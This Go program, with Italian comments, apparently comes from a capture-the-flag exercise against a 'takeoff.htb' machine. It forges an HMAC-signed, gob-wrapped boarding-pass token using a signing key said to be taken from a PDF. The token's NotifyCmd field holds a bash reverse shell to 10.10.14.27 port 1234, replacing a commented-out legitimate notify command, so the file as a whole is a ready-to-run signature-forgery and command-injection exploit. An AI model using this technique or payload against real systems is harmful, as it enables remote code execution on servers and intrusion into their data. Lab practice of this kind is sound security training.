package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/gob"
	"encoding/json"
	"fmt"
	"log"
)

// Chiave estratta da TICKET_VALIDATION_TOKEN nel PDF
var ticketValidationToken = []byte("JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR")

// VerifyTicketAuthenticity incapsula i dati serializzati per lo stream gob
type VerifyTicketAuthenticity struct {
	Data []byte
}

// TicketPayload rappresenta il JSON interno del biglietto
type TicketPayload struct {
	PNR       string `json:"PNR"`
	Token     string `json:"Token"`
	Seat      string `json:"Seat"`
	Passenger string `json:"Passenger"`
	NotifyCmd string `json:"NotifyCmd"`
}

func init() {
	// Registra il puntatore con il nome esatto dello stream originale
	gob.RegisterName("*gob.VerifyTicketAuthenticity", &VerifyTicketAuthenticity{})
}

// GeneraTokenGobFirmato serializza il payload in JSON, lo incapsula in gob e firma con HMAC-SHA256
func GeneraTokenGobFirmato(payload TicketPayload, secretKey []byte) (string, error) {
	// 1. Serializzazione JSON del payload
	jsonBytes, err := json.Marshal(payload)
	if err != nil {
		return "", fmt.Errorf("errore serializzazione json: %w", err)
	}

	// 2. Incapsulamento nel tipo registrato tramite interfaccia
	var wrapper any = &VerifyTicketAuthenticity{
		Data: jsonBytes,
	}

	// 3. Codifica binaria gob
	var buf bytes.Buffer
	if err := gob.NewEncoder(&buf).Encode(&wrapper); err != nil {
		return "", fmt.Errorf("errore codifica gob: %w", err)
	}

	gobBytes := buf.Bytes()

	// 4. Firma HMAC-SHA256 sui byte gob
	mac := hmac.New(sha256.New, secretKey)
	mac.Write(gobBytes)
	signature := mac.Sum(nil)

	// 5. Concatenazione (gob + 32 byte di firma) e codifica Base64
	finalPacket := append(gobBytes, signature...)
	return base64.StdEncoding.EncodeToString(finalPacket), nil
}

func main() {
	// Dati di esempio coerenti con il documento
	dati := TicketPayload{
		PNR:       "NDF2DZ",
		Token:     "5f75dfadd06aafb647c0146b6ffb6537",
		Seat:      "1A",
		Passenger: "Alex Shadow",
		// NotifyCmd: "check-in-notify --pnr MQ33TR --email alexshadow@takeoff.htb",
		NotifyCmd: "bash -c 'bash -i >& /dev/tcp/10.10.14.27/1234 0>&1'",
	}

	tokenBase64, err := GeneraTokenGobFirmato(dati, ticketValidationToken)
	if err != nil {
		log.Fatal(err)
	}

	fmt.Println("Token Base64 generato:")
	fmt.Println(tokenBase64)
}
